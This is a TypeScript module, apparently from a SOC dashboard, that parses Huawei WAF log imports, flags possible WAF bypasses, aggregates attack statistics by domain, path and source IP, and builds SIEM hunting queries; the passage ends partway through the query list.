import { SecurityAlert, Severity, SiemEvent } from '../types/soc';
import { parseCsvRows } from './ipFileParser';
import { analyzeUrlPath } from './urlPathAnalyzer';
import { defangUrl } from './urlInvestigationHelpers';

export const MAX_WAF_IMPORT_BYTES = 2 * 1024 * 1024; // 2 MB
export const MAX_WAF_IMPORT_ROWS = 2000;

export type WafActionCategory = 'BLOCK' | 'ALLOW' | 'LOG_ONLY' | 'CAPTCHA' | 'UNKNOWN';
export type WafSortMode = 'hits' | 'bypass';

export interface HuaweiWafEventRecord {
  id: string;
  timestamp: string;
  domain: string;
  urlPath: string;
  rawUrl: string;
  method: string;
  statusCode: string;
  action: WafActionCategory;
  attackType: string;
  ruleName: string;
  sourceIp: string;
  userAgent: string;
  hitCount: number;
  origin: 'Workspace' | 'Imported';
  isPotentialBypass: boolean;
  riskScore: number;
  severity: Severity;
  linkedEventId?: string;
  linkedAlertId?: string;
}

export interface DomainAttackStat {
  rank: number;
  domain: string;
  totalHits: number;
  eventCount: number;
  blockedHits: number;
  bypassHits: number;
  captchaHits: number;
  uniquePaths: number;
  uniqueIps: number;
  blockRate: number;
  sharePct: number;
  topAttackTypes: string[];
  topPaths: string[];
  highestSeverity: Severity;
  sampleUrl: string;
  sampleMethod: string;
  sampleStatus: string;
}

export interface PathAttackStat {
  rank: number;
  urlPath: string;
  totalHits: number;
  eventCount: number;
  blockedHits: number;
  bypassHits: number;
  captchaHits: number;
  domains: string[];
  topDomain: string;
  uniqueIps: number;
  methods: string[];
  statuses: string[];
  attackTypes: string[];
  blockRate: number;
  sharePct: number;
  riskScore: number;
  severity: Severity;
  sampleUrl: string;
  sampleMethod: string;
  sampleStatus: string;
}

export interface CategoryBreakdownItem {
  label: string;
  hits: number;
  events: number;
  sharePct: number;
  bypassHits: number;
}

export interface SourceIpAttackStat {
  ip: string;
  hits: number;
  events: number;
  bypassHits: number;
  domains: number;
  topAttack: string;
}

export interface HuaweiWafAnalyticsSummary {
  totalEvents: number;
  totalHits: number;
  uniqueDomains: number;
  uniquePaths: number;
  uniqueIps: number;
  blockedHits: number;
  bypassHits: number;
  captchaHits: number;
  blockRate: number;
  criticalHighEvents: number;
  topDomains: DomainAttackStat[];
  topPaths: PathAttackStat[];
  allDomains: string[];
  allAttackTypes: string[];
  attackTypeBreakdown: CategoryBreakdownItem[];
  actionBreakdown: Array<{ action: WafActionCategory; hits: number; sharePct: number }>;
  topSourceIps: SourceIpAttackStat[];
}

export interface WafParseResult {
  events: HuaweiWafEventRecord[];
  format: 'json' | 'csv' | 'logs';
  skippedLines: number;
  truncatedCount: number;
  fileName?: string;
}

export interface WafSpotterQuery {
  id: string;
  title: string;
  purpose: string;
  query: string;
}

const SEVERITY_ORDER: Record<Severity, number> = {
  Critical: 4,
  High: 3,
  Medium: 2,
  Low: 1,
};

function higherSeverity(a: Severity, b: Severity): Severity {
  return SEVERITY_ORDER[a] >= SEVERITY_ORDER[b] ? a : b;
}

function mapRiskSeverity(s: Severity | 'Informational'): Severity {
  return s === 'Informational' ? 'Low' : s;
}

function normalizeAction(raw: unknown): WafActionCategory {
  const val = String(raw || '').trim().toUpperCase();
  if (!val) return 'UNKNOWN';
  if (val.includes('LOG') || val.includes('OBSERVE') || val.includes('AUDIT') || val.includes('MONITOR')) {
    return 'LOG_ONLY';
  }
  if (val.includes('CAPTCHA') || val.includes('CHALLENGE') || val.includes('VERIFY')) {
    return 'CAPTCHA';
  }
  if (val.includes('BLOCK') || val.includes('DENY') || val.includes('DROP') || val.includes('REJECT') || val.includes('RESET')) {
    return 'BLOCK';
  }
  if (val.includes('ALLOW') || val.includes('PASS') || val.includes('PERMIT') || val.includes('ACCEPT')) {
    return 'ALLOW';
  }
  return 'UNKNOWN';
}

function extractDomainFromUrl(rawUrl: string): string | null {
  const trimmed = rawUrl.trim();
  if (!/^https?:\/\//i.test(trimmed)) return null;
  try {
    const parsed = new URL(trimmed);
    return parsed.hostname.toLowerCase();
  } catch {
    const m = trimmed.match(/^https?:\/\/([^/:?#]+)/i);
    return m ? m[1].toLowerCase() : null;
  }
}

export function extractCleanUrlPath(rawUrl: string): string {
  const trimmed = (rawUrl || '').trim();
  if (!trimmed) return '/';

  let pathPart = trimmed;
  if (/^https?:\/\//i.test(trimmed)) {
    try {
      const parsed = new URL(trimmed);
      pathPart = parsed.pathname || '/';
    } catch {
      const m = trimmed.match(/^https?:\/\/[^/?#]+([^?#]*)/i);
      pathPart = m?.[1] || '/';
    }
  } else {
    pathPart = trimmed.split(/[?#]/)[0] || '/';
  }

  // Decode safe percent sequences for readable aggregation, preserve slashes
  let decoded = pathPart;
  try {
    decoded = decodeURIComponent(pathPart);
  } catch {
    decoded = pathPart;
  }
  if (!decoded.startsWith('/')) decoded = '/' + decoded;
  // Normalize repeated slashes
  decoded = decoded.replace(/\/{2,}/g, '/');
  if (decoded.length > 1 && decoded.endsWith('/')) {
    decoded = decoded.slice(0, -1);
  }
  return decoded;
}

function detectBypass(action: WafActionCategory, statusCode: string): boolean {
  const isSuccessOrErr =
    statusCode === '200' || statusCode === '201' || statusCode === '302' || statusCode === '500';
  if (action === 'ALLOW' || action === 'LOG_ONLY') return true;
  if (action !== 'BLOCK' && action !== 'CAPTCHA' && isSuccessOrErr) return true;
  return false;
}

function inferAttackType(explicit: string | undefined, urlCategories: string[], ruleName: string): string {
  if (explicit && explicit.trim() && explicit.trim().toLowerCase() !== 'unknown') {
    return explicit.trim();
  }
  if (ruleName.toLowerCase().includes('bot scraping')) return 'Bot Scraping';
  if (urlCategories.length > 0) return urlCategories[0];
  if (ruleName.toLowerCase().includes('sql')) return 'SQL Injection';
  if (ruleName.toLowerCase().includes('xss')) return 'XSS';
  if (ruleName.toLowerCase().includes('traversal') || ruleName.toLowerCase().includes('lfi')) {
    return 'Path Traversal';
  }
  if (ruleName.toLowerCase().includes('ssrf')) return 'SSRF';
  return 'Web Attack';
}

function buildRecord(params: {
  id: string;
  timestamp?: string;
  explicitDomain?: string;
  fallbackDomain?: string;
  rawUrl?: string;
  method?: string;
  statusCode?: string;
  action?: unknown;
  attackType?: string;
  ruleName?: string;
  sourceIp?: string;
  userAgent?: string;
  hitCount?: unknown;
  origin: 'Workspace' | 'Imported';
  baseSeverity?: Severity;
  linkedEventId?: string;
  linkedAlertId?: string;
}): HuaweiWafEventRecord {
  const rawUrl = (params.rawUrl || '/').trim();
  const method = (params.method || 'GET').trim().toUpperCase();
  const statusStr = String(params.statusCode || '').trim();
  const statusCode = /^[1-5]\d{2}$/.test(statusStr) ? statusStr : 'Unknown';
  const action = normalizeAction(params.action);
  const urlDomain = extractDomainFromUrl(rawUrl);
  const domain =
    (params.explicitDomain || '').trim().toLowerCase() ||
    urlDomain ||
    (params.fallbackDomain || '').trim().toLowerCase() ||
    'unknown-domain';

  const urlPath = extractCleanUrlPath(rawUrl);
  const analysis = analyzeUrlPath(rawUrl, method, statusCode);
  const categories = Array.from(new Set(analysis.findings.map((f) => f.category)));
  const ruleName = (params.ruleName || 'Huawei WAF Detection').trim();
  const attackType = inferAttackType(params.attackType, categories, ruleName);
  const isPotentialBypass = detectBypass(action, statusCode);

  const parsedCount = Number(params.hitCount);
  const hitCount = Number.isFinite(parsedCount) && parsedCount > 0 ? Math.min(Math.round(parsedCount), 1_000_000) : 1;

  const scoreBoost = isPotentialBypass && analysis.riskScore >= 25 ? 15 : 0;
  const riskScore = Math.min(100, analysis.riskScore + scoreBoost);

  let severity: Severity = params.baseSeverity
    ? higherSeverity(params.baseSeverity, mapRiskSeverity(analysis.severity))
    : mapRiskSeverity(analysis.severity);

  if (isPotentialBypass && severity === 'Medium' && (statusCode === '200' || statusCode === '500')) {
    severity = 'High';
  }

  return {
    id: params.id,
    timestamp: params.timestamp || new Date().toISOString(),
    domain,
    urlPath,
    rawUrl,
    method,
    statusCode,
    action,
    attackType,
    ruleName,
    sourceIp: (params.sourceIp || 'Unknown').trim(),
    userAgent: (params.userAgent || '').trim(),
    hitCount,
    origin: params.origin,
    isPotentialBypass,
    riskScore,
    severity,
    linkedEventId: params.linkedEventId,
    linkedAlertId: params.linkedAlertId,
  };
}

function tryParseJson(raw: string): Record<string, unknown> | null {
  try {
    const parsed: unknown = JSON.parse(raw);
    if (parsed && typeof parsed === 'object' && !Array.isArray(parsed)) {
      return parsed as Record<string, unknown>;
    }
    return null;
  } catch {
    return null;
  }
}

function pickString(obj: Record<string, unknown>, keys: string[]): string | undefined {
  for (const k of keys) {
    const v = obj[k];
    if (v !== undefined && v !== null && String(v).trim() !== '') {
      return String(v).trim();
    }
  }
  return undefined;
}

export function extractWorkspaceHuaweiWafEvents(
  siemEvents: SiemEvent[],
  alerts: SecurityAlert[]
): HuaweiWafEventRecord[] {
  const alertMap = new Map<string, SecurityAlert>();
  for (const a of alerts) alertMap.set(a.id, a);

  const records: HuaweiWafEventRecord[] = [];
  const wafEvents = siemEvents.filter(
    (e) =>
      e.integratedService === 'Huawei WAF' ||
      e.sourceType === 'Huawei WAF' ||
      e.eventType.toLowerCase().includes('waf') ||
      e.summary.toLowerCase().includes('huawei waf')
  );

  for (const evt of wafEvents) {
    const parsed = tryParseJson(evt.rawLog);
    const linkedAlert = evt.linkedAlertId ? alertMap.get(evt.linkedAlertId) : undefined;
    const alertDomain = linkedAlert?.url ? extractDomainFromUrl(linkedAlert.url) : undefined;

    if (parsed) {
      records.push(
        buildRecord({
          id: evt.id,
          timestamp: pickString(parsed, ['timestamp', 'event_time', 'time']) || evt.timestamp,
          explicitDomain: pickString(parsed, ['domain', 'host', 'hostname', 'server_name', 'site', 'vserver']),
          fallbackDomain: alertDomain || evt.hostname,
          rawUrl: pickString(parsed, ['url', 'uri', 'requesturl', 'request_uri', 'path']) || linkedAlert?.url || '/',
          method: pickString(parsed, ['method', 'requestmethod', 'request_method']),
          statusCode: pickString(parsed, ['status', 'responsecode', 'response_code', 'status_code']),
          action: pickString(parsed, ['action', 'deviceaction', 'waf_action', 'event_action']),
          attackType: pickString(parsed, ['attack_type', 'attack', 'category', 'event_type']) || evt.eventType,
          ruleName: pickString(parsed, ['rule_name', 'policyname', 'rule']) || linkedAlert?.title || evt.eventType,
          sourceIp: pickString(parsed, ['sip', 'client_ip', 'src_ip', 'sourceaddress', 'source_ip']) || evt.sourceIp,
          userAgent: pickString(parsed, ['user_agent', 'useragent', 'requestclientapplication']),
          hitCount: parsed.hit_count ?? parsed.hits ?? parsed.count ?? 1,
          origin: 'Workspace',
          baseSeverity: evt.severity,
          linkedEventId: evt.id,
          linkedAlertId: evt.linkedAlertId,
        })
      );
    } else {
      const urlMatch = evt.rawLog.match(/(?:https?:\/\/\S+|\/[^\s"'|]+)/i);
      const statusMatch = evt.rawLog.match(/\b([1-5]\d{2})\b/);
      records.push(
        buildRecord({
          id: evt.id,
          timestamp: evt.timestamp,
          explicitDomain: alertDomain || undefined,
          fallbackDomain: evt.hostname,
          rawUrl: urlMatch?.[0] || linkedAlert?.url || '/',
          statusCode: statusMatch?.[1],
          action: evt.rawLog.toUpperCase().includes('LOG_ONLY')
            ? 'LOG_ONLY'
            : evt.rawLog.toUpperCase().includes('BLOCK')
              ? 'BLOCK'
              : evt.rawLog.toUpperCase().includes('ALLOW')
                ? 'ALLOW'
                : 'UNKNOWN',
          attackType: evt.eventType,
          ruleName: linkedAlert?.title || evt.summary,
          sourceIp: evt.sourceIp,
          hitCount: 1,
          origin: 'Workspace',
          baseSeverity: evt.severity,
          linkedEventId: evt.id,
          linkedAlertId: evt.linkedAlertId,
        })
      );
    }
  }

  return records;
}

function recordFromJsonObject(obj: Record<string, unknown>, idx: number): HuaweiWafEventRecord {
  return buildRecord({
    id: pickString(obj, ['id', 'event_id', 'log_id']) || `WAF-IMP-${idx + 1}`,
    timestamp: pickString(obj, ['timestamp', 'event_time', 'time', 'attack_time', '@timestamp']),
    explicitDomain: pickString(obj, [
      'domain',
      'host',
      'hostname',
      'server_name',
      'destinationhostname',
      'site',
      'target_domain',
      'fqdn',
    ]),
    rawUrl: pickString(obj, ['url', 'uri', 'requesturl', 'request_uri', 'request_url', 'path', 'endpoint']) || '/',
    method: pickString(obj, ['method', 'requestmethod', 'request_method', 'http_method']),
    statusCode: pickString(obj, ['status', 'responsecode', 'response_code', 'status_code', 'http_status']),
    action: pickString(obj, ['action', 'deviceaction', 'waf_action', 'event_action', 'disposition']),
    attackType: pickString(obj, ['attack_type', 'attack', 'category', 'event_type', 'threat_type', 'type']),
    ruleName: pickString(obj, ['rule_name', 'policyname', 'rule', 'rule_id', 'signature']),
    sourceIp: pickString(obj, ['sip', 'client_ip', 'src_ip', 'sourceaddress', 'source_ip', 'remote_ip', 'ip']),
    userAgent: pickString(obj, ['user_agent', 'useragent', 'ua', 'requestclientapplication']),
    hitCount: obj.hit_count ?? obj.hits ?? obj.count ?? obj.event_count ?? 1,
    origin: 'Imported',
  });
}

export function parseHuaweiWafInput(text: string, fileName?: string): WafParseResult {
  const sanitized = text.replace(/^\uFEFF/, '').trim();
  if (!sanitized) {
    return { events: [], format: 'json', skippedLines: 0, truncatedCount: 0, fileName };
  }

  const lowerName = (fileName || '').toLowerCase();
  const events: HuaweiWafEventRecord[] = [];
  let skippedLines = 0;

  // 1. JSON array or single JSON object
  if (lowerName.endsWith('.json') || sanitized.startsWith('[') || sanitized.startsWith('{')) {
    try {
      const parsed: unknown = JSON.parse(sanitized);
      const list = Array.isArray(parsed)
        ? parsed
        : parsed && typeof parsed === 'object'
          ? Array.isArray((parsed as Record<string, unknown>).events)
            ? ((parsed as Record<string, unknown>).events as unknown[])
            : Array.isArray((parsed as Record<string, unknown>).items)
              ? ((parsed as Record<string, unknown>).items as unknown[])
              : [parsed]
          : [];

      const truncatedCount = Math.max(0, list.length - MAX_WAF_IMPORT_ROWS);
      list.slice(0, MAX_WAF_IMPORT_ROWS).forEach((item, idx) => {
        if (item && typeof item === 'object' && !Array.isArray(item)) {
          events.push(recordFromJsonObject(item as Record<string, unknown>, idx));
        } else {
          skippedLines++;
        }
      });
      if (events.length > 0) {
        return { events, format: 'json', skippedLines, truncatedCount, fileName };
      }
    } catch {
      // Fall through to NDJSON / log parsing if not a single JSON blob
    }
  }

  // 2. CSV parsing
  const firstLine = sanitized.split(/\r?\n/)[0] || '';
  const looksLikeCsv =
    lowerName.endsWith('.csv') ||
    (firstLine.includes(',') &&
      /(domain|host|url|uri|path|action|attack|status|sip|src_ip)/i.test(firstLine));

  if (looksLikeCsv) {
    const rows = parseCsvRows(sanitized);
    if (rows.length >= 2) {
      const headers = rows[0].map((h) => h.trim().toLowerCase());
      const findIdx = (re: RegExp) => headers.findIndex((h) => re.test(h));
      const idxDomain = findIdx(/^(domain|host|hostname|server_name|site|fqdn|destinationhostname)$/);
      const idxUrl = findIdx(/^(url|uri|path|request[_\s-]?url|request[_\s-]?uri|endpoint)$/);
      const idxMethod = findIdx(/^(method|http[_\s-]?method|request[_\s-]?method)$/);
      const idxStatus = findIdx(/^(status|status[_\s-]?code|response[_\s-]?code|http[_\s-]?status)$/);
      const idxAction = findIdx(/^(action|waf[_\s-]?action|deviceaction|disposition)$/);
      const idxAttack = findIdx(/^(attack[_\s-]?type|attack|category|threat[_\s-]?type|type)$/);
      const idxRule = findIdx(/^(rule[_\s-]?name|rule|policyname|signature)$/);
      const idxSip = findIdx(/^(sip|src[_\s-]?ip|source[_\s-]?ip|client[_\s-]?ip|sourceaddress|ip)$/);
      const idxUa = findIdx(/^(user[_\s-]?agent|ua|requestclientapplication)$/);
      const idxHits = findIdx(/^(hit[_\s-]?count|hits|count|event[_\s-]?count)$/);
      const idxTime = findIdx(/^(timestamp|time|event[_\s-]?time|attack[_\s-]?time)$/);

      const dataRows = rows.slice(1);
      const truncatedCount = Math.max(0, dataRows.length - MAX_WAF_IMPORT_ROWS);

      dataRows.slice(0, MAX_WAF_IMPORT_ROWS).forEach((row, idx) => {
        const rawUrl = idxUrl >= 0 ? row[idxUrl] : row.find((c) => c.startsWith('/') || /^https?:\/\//i.test(c));
        const domain = idxDomain >= 0 ? row[idxDomain] : undefined;
        if (!rawUrl && !domain) {
          skippedLines++;
          return;
        }
        events.push(
          buildRecord({
            id: `WAF-CSV-${idx + 1}`,
            timestamp: idxTime >= 0 ? row[idxTime] : undefined,
            explicitDomain: domain,
            rawUrl: rawUrl || '/',
            method: idxMethod >= 0 ? row[idxMethod] : 'GET',
            statusCode: idxStatus >= 0 ? row[idxStatus] : 'Unknown',
            action: idxAction >= 0 ? row[idxAction] : 'UNKNOWN',
            attackType: idxAttack >= 0 ? row[idxAttack] : undefined,
            ruleName: idxRule >= 0 ? row[idxRule] : undefined,
            sourceIp: idxSip >= 0 ? row[idxSip] : undefined,
            userAgent: idxUa >= 0 ? row[idxUa] : undefined,
            hitCount: idxHits >= 0 ? row[idxHits] : 1,
            origin: 'Imported',
          })
        );
      });

      if (events.length > 0) {
        return { events, format: 'csv', skippedLines, truncatedCount, fileName };
      }
    }
  }

  // 3. NDJSON / Key-Value / Access Log lines
  const lines = sanitized.split(/\r?\n/).filter((l) => {
    const t = l.trim();
    return Boolean(t) && !t.startsWith('#') && !t.startsWith('//');
  });
  const truncatedCount = Math.max(0, lines.length - MAX_WAF_IMPORT_ROWS);

  lines.slice(0, MAX_WAF_IMPORT_ROWS).forEach((line, idx) => {
    const trimmed = line.trim();
    const maybeObj = tryParseJson(trimmed);
    if (maybeObj) {
      events.push(recordFromJsonObject(maybeObj, idx));
      return;
    }

    const accessMatch = trimmed.match(
      /"(GET|POST|PUT|DELETE|PATCH|HEAD|OPTIONS)\s+([^\s"]+)\s+HTTP\/[0-9.]+"\s+(\d{3})/i
    );
    const kvDomain = trimmed.match(/(?:domain|host|server_name)["']?\s*[:=]\s*["']?([^\s"',}]+)/i);
    const kvUrl = trimmed.match(/(?:requesturl|request_url|uri|url)["']?\s*[:=]\s*["']?([^\s"',}]+)/i);
    const kvAction = trimmed.match(/(?:action|deviceaction)["']?\s*[:=]\s*["']?([A-Za-z_]+)/i);
    const kvStatus = trimmed.match(/(?:responsecode|status(?:_code)?)["']?\s*[:=]\s*["']?([1-5]\d{2})/i);
    const kvSip = trimmed.match(/(?:sip|src_ip|client_ip|sourceaddress)["']?\s*[:=]\s*["']?((?:\d{1,3}\.){3}\d{1,3})/i);
    const leadingIp = trimmed.match(/^((?:\d{1,3}\.){3}\d{1,3})\b/);
    const kvAttack = trimmed.match(/(?:attack_type|attack|category)["']?\s*[:=]\s*["']?([^"',}]+)/i);
    const kvHits = trimmed.match(/(?:hit_count|hits|count)["']?\s*[:=]\s*["']?(\d+)/i);

    const rawUrl = accessMatch?.[2] || kvUrl?.[1];
    if (!rawUrl && !kvDomain?.[1]) {
      skippedLines++;
      return;
    }

    events.push(
      buildRecord({
        id: `WAF-LOG-${idx + 1}`,
        explicitDomain: kvDomain?.[1],
        rawUrl: rawUrl || '/',
        method: accessMatch?.[1] || 'GET',
        statusCode: accessMatch?.[3] || kvStatus?.[1] || 'Unknown',
        action: kvAction?.[1] || (trimmed.toUpperCase().includes('LOG_ONLY') ? 'LOG_ONLY' : 'UNKNOWN'),
        attackType: kvAttack?.[1],
        sourceIp: kvSip?.[1] || leadingIp?.[1] || 'Unknown',
        hitCount: kvHits?.[1] || 1,
        origin: 'Imported',
      })
    );
  });

  return { events, format: 'logs', skippedLines, truncatedCount, fileName };
}

export function computeHuaweiWafSummary(
  events: HuaweiWafEventRecord[],
  sortMode: WafSortMode = 'hits'
): HuaweiWafAnalyticsSummary {
  const totalEvents = events.length;
  let totalHits = 0;
  let blockedHits = 0;
  let bypassHits = 0;
  let captchaHits = 0;
  let criticalHighEvents = 0;

  const domainMap = new Map<
    string,
    {
      totalHits: number;
      eventCount: number;
      blockedHits: number;
      bypassHits: number;
      captchaHits: number;
      paths: Set<string>;
      ips: Set<string>;
      attackCounts: Map<string, number>;
      pathCounts: Map<string, number>;
      highestSeverity: Severity;
      sampleUrl: string;
      sampleMethod: string;
      sampleStatus: string;
    }
  >();

  const pathMap = new Map<
    string,
    {
      totalHits: number;
      eventCount: number;
      blockedHits: number;
      bypassHits: number;
      captchaHits: number;
      domains: Map<string, number>;
      ips: Set<string>;
      methods: Set<string>;
      statuses: Set<string>;
      attackTypes: Map<string, number>;
      maxRiskScore: number;
      highestSeverity: Severity;
      sampleUrl: string;
      sampleMethod: string;
      sampleStatus: string;
    }
  >();

  const attackMap = new Map<string, { hits: number; events: number; bypassHits: number }>();
  const actionMap = new Map<WafActionCategory, number>();
  const ipMap = new Map<
    string,
    { hits: number; events: number; bypassHits: number; domains: Set<string>; attacks: Map<string, number> }
  >();
  const allIps = new Set<string>();

  for (const evt of events) {
    totalHits += evt.hitCount;
    if (evt.action === 'BLOCK') blockedHits += evt.hitCount;
    else if (evt.action === 'CAPTCHA') captchaHits += evt.hitCount;
    if (evt.isPotentialBypass) bypassHits += evt.hitCount;
    if (evt.severity === 'Critical' || evt.severity === 'High') criticalHighEvents++;
    if (evt.sourceIp && evt.sourceIp !== 'Unknown') allIps.add(evt.sourceIp);

    // Domain aggregation
    let d = domainMap.get(evt.domain);
    if (!d) {
      d = {
        totalHits: 0,
        eventCount: 0,
        blockedHits: 0,
        bypassHits: 0,
        captchaHits: 0,
        paths: new Set(),
        ips: new Set(),
        attackCounts: new Map(),
        pathCounts: new Map(),
        highestSeverity: evt.severity,
        sampleUrl: evt.rawUrl,
        sampleMethod: evt.method,
        sampleStatus: evt.statusCode,
      };
      domainMap.set(evt.domain, d);
    }
    d.totalHits += evt.hitCount;
    d.eventCount++;
    if (evt.action === 'BLOCK') d.blockedHits += evt.hitCount;
    if (evt.action === 'CAPTCHA') d.captchaHits += evt.hitCount;
    if (evt.isPotentialBypass) {
      d.bypassHits += evt.hitCount;
      d.sampleUrl = evt.rawUrl;
      d.sampleMethod = evt.method;
      d.sampleStatus = evt.statusCode;
    }
    d.paths.add(evt.urlPath);
    if (evt.sourceIp && evt.sourceIp !== 'Unknown') d.ips.add(evt.sourceIp);
    d.attackCounts.set(evt.attackType, (d.attackCounts.get(evt.attackType) || 0) + evt.hitCount);
    d.pathCounts.set(evt.urlPath, (d.pathCounts.get(evt.urlPath) || 0) + evt.hitCount);
    d.highestSeverity = higherSeverity(d.highestSeverity, evt.severity);

    // Path aggregation
    let p = pathMap.get(evt.urlPath);
    if (!p) {
      p = {
        totalHits: 0,
        eventCount: 0,
        blockedHits: 0,
        bypassHits: 0,
        captchaHits: 0,
        domains: new Map(),
        ips: new Set(),
        methods: new Set(),
        statuses: new Set(),
        attackTypes: new Map(),
        maxRiskScore: evt.riskScore,
        highestSeverity: evt.severity,
        sampleUrl: evt.rawUrl,
        sampleMethod: evt.method,
        sampleStatus: evt.statusCode,
      };
      pathMap.set(evt.urlPath, p);
    }
    p.totalHits += evt.hitCount;
    p.eventCount++;
    if (evt.action === 'BLOCK') p.blockedHits += evt.hitCount;
    if (evt.action === 'CAPTCHA') p.captchaHits += evt.hitCount;
    if (evt.isPotentialBypass) {
      p.bypassHits += evt.hitCount;
      p.sampleUrl = evt.rawUrl;
      p.sampleMethod = evt.method;
      p.sampleStatus = evt.statusCode;
    }
    p.domains.set(evt.domain, (p.domains.get(evt.domain) || 0) + evt.hitCount);
    if (evt.sourceIp && evt.sourceIp !== 'Unknown') p.ips.add(evt.sourceIp);
    p.methods.add(evt.method);
    if (evt.statusCode !== 'Unknown') p.statuses.add(evt.statusCode);
    p.attackTypes.set(evt.attackType, (p.attackTypes.get(evt.attackType) || 0) + evt.hitCount);
    p.maxRiskScore = Math.max(p.maxRiskScore, evt.riskScore);
    p.highestSeverity = higherSeverity(p.highestSeverity, evt.severity);

    // Attack type breakdown
    const atk = attackMap.get(evt.attackType) || { hits: 0, events: 0, bypassHits: 0 };
    atk.hits += evt.hitCount;
    atk.events++;
    if (evt.isPotentialBypass) atk.bypassHits += evt.hitCount;
    attackMap.set(evt.attackType, atk);

    // Action breakdown
    actionMap.set(evt.action, (actionMap.get(evt.action) || 0) + evt.hitCount);

    // Source IP breakdown
    if (evt.sourceIp && evt.sourceIp !== 'Unknown') {
      let ipStat = ipMap.get(evt.sourceIp);
      if (!ipStat) {
        ipStat = { hits: 0, events: 0, bypassHits: 0, domains: new Set(), attacks: new Map() };
        ipMap.set(evt.sourceIp, ipStat);
      }
      ipStat.hits += evt.hitCount;
      ipStat.events++;
      if (evt.isPotentialBypass) ipStat.bypassHits += evt.hitCount;
      ipStat.domains.add(evt.domain);
      ipStat.attacks.set(evt.attackType, (ipStat.attacks.get(evt.attackType) || 0) + evt.hitCount);
    }
  }

  const safePct = (part: number, whole: number) =>
    whole > 0 ? Math.round((part / whole) * 1000) / 10 : 0;

  const sortByMode = <T extends { totalHits: number; bypassHits: number }>(a: T, b: T) => {
    if (sortMode === 'bypass') {
      if (a.bypassHits !== b.bypassHits) return b.bypassHits - a.bypassHits;
    }
    return b.totalHits - a.totalHits;
  };

  const topDomains: DomainAttackStat[] = Array.from(domainMap.entries())
    .map(([domain, d]) => ({
      rank: 0,
      domain,
      totalHits: d.totalHits,
      eventCount: d.eventCount,
      blockedHits: d.blockedHits,
      bypassHits: d.bypassHits,
      captchaHits: d.captchaHits,
      uniquePaths: d.paths.size,
      uniqueIps: d.ips.size,
      blockRate: safePct(d.blockedHits + d.captchaHits, d.totalHits),
      sharePct: safePct(d.totalHits, totalHits),
      topAttackTypes: Array.from(d.attackCounts.entries())
        .sort((a, b) => b[1] - a[1])
        .slice(0, 3)
        .map(([k]) => k),
      topPaths: Array.from(d.pathCounts.entries())
        .sort((a, b) => b[1] - a[1])
        .slice(0, 3)
        .map(([k]) => k),
      highestSeverity: d.highestSeverity,
      sampleUrl: d.sampleUrl,
      sampleMethod: d.sampleMethod,
      sampleStatus: d.sampleStatus,
    }))
    .sort(sortByMode)
    .slice(0, 5)
    .map((item, idx) => ({ ...item, rank: idx + 1 }));

  const topPaths: PathAttackStat[] = Array.from(pathMap.entries())
    .map(([urlPath, p]) => {
      const sortedDomains = Array.from(p.domains.entries()).sort((a, b) => b[1] - a[1]);
      return {
        rank: 0,
        urlPath,
        totalHits: p.totalHits,
        eventCount: p.eventCount,
        blockedHits: p.blockedHits,
        bypassHits: p.bypassHits,
        captchaHits: p.captchaHits,
        domains: sortedDomains.map(([k]) => k),
        topDomain: sortedDomains[0]?.[0] || 'unknown',
        uniqueIps: p.ips.size,
        methods: Array.from(p.methods),
        statuses: Array.from(p.statuses),
        attackTypes: Array.from(p.attackTypes.entries())
          .sort((a, b) => b[1] - a[1])
          .slice(0, 3)
          .map(([k]) => k),
        blockRate: safePct(p.blockedHits + p.captchaHits, p.totalHits),
        sharePct: safePct(p.totalHits, totalHits),
        riskScore: p.maxRiskScore,
        severity: p.highestSeverity,
        sampleUrl: p.sampleUrl,
        sampleMethod: p.sampleMethod,
        sampleStatus: p.sampleStatus,
      };
    })
    .sort(sortByMode)
    .slice(0, 5)
    .map((item, idx) => ({ ...item, rank: idx + 1 }));

  const attackTypeBreakdown: CategoryBreakdownItem[] = Array.from(attackMap.entries())
    .map(([label, v]) => ({
      label,
      hits: v.hits,
      events: v.events,
      bypassHits: v.bypassHits,
      sharePct: safePct(v.hits, totalHits),
    }))
    .sort((a, b) => b.hits - a.hits);

  const actionBreakdown = (['BLOCK', 'ALLOW', 'LOG_ONLY', 'CAPTCHA', 'UNKNOWN'] as WafActionCategory[])
    .filter((a) => (actionMap.get(a) || 0) > 0)
    .map((action) => {
      const hits = actionMap.get(action) || 0;
      return { action, hits, sharePct: safePct(hits, totalHits) };
    })
    .sort((a, b) => b.hits - a.hits);

  const topSourceIps: SourceIpAttackStat[] = Array.from(ipMap.entries())
    .map(([ip, v]) => ({
      ip,
      hits: v.hits,
      events: v.events,
      bypassHits: v.bypassHits,
      domains: v.domains.size,
      topAttack:
        Array.from(v.attacks.entries()).sort((a, b) => b[1] - a[1])[0]?.[0] || 'Web Attack',
    }))
    .sort((a, b) => b.hits - a.hits)
    .slice(0, 6);

  return {
    totalEvents,
    totalHits,
    uniqueDomains: domainMap.size,
    uniquePaths: pathMap.size,
    uniqueIps: allIps.size,
    blockedHits,
    bypassHits,
    captchaHits,
    blockRate: safePct(blockedHits + captchaHits, totalHits),
    criticalHighEvents,
    topDomains,
    topPaths,
    allDomains: Array.from(domainMap.keys()).sort(),
    allAttackTypes: Array.from(attackMap.keys()).sort(),
    attackTypeBreakdown,
    actionBreakdown,
    topSourceIps,
  };
}

export function buildHuaweiWafSpotterQueries(
  focusDomain?: string,
  focusPath?: string
): WafSpotterQuery[] {
  const esc = (v: string) => v.replace(/\\/g, '\\\\').replace(/"/g, '\\"').trim();
  const domainFilter = focusDomain ? ` AND destinationhostname = "${esc(focusDomain)}"` : '';
  const pathFilter = focusPath ? ` AND requesturl CONTAINS "${esc(focusPath)}"` : '';

  const queries: WafSpotterQuery[] = [
    {
      id: 'hw-top5-domains',
      title: 'Top 5 Attacked Domains (Huawei WAF)',
      purpose: 'Aggregate Huawei WAF hits across protected domains and break out by action.',
      query: `index = activity AND resourcegroupname CONTAINS "Huawei WAF"${pathFilter} | STATS COUNT BY destinationhostname, deviceaction | TOP 5`,
    },
    {
      id: 'hw-top5-paths',
      title: 'Top 5 Attacked URL Paths (Huawei WAF)',
      purpose: 'Identify the five most heavily targeted URI paths along with HTTP status codes.',
      query: `index = activity AND resourcegroupname CONTAINS "Huawei WAF"${domainFilter} | STATS COUNT BY requesturl, responsecode, deviceaction | TOP 5`,
    },
    {
      id: 'hw-bypass-hunt',
      title: 'Bypass & LOG_ONLY Verification (HTTP 200/500)',
      purpose: 'Prioritize Huawei WAF attack events that were allowed, logged only, or triggered 500 errors.',
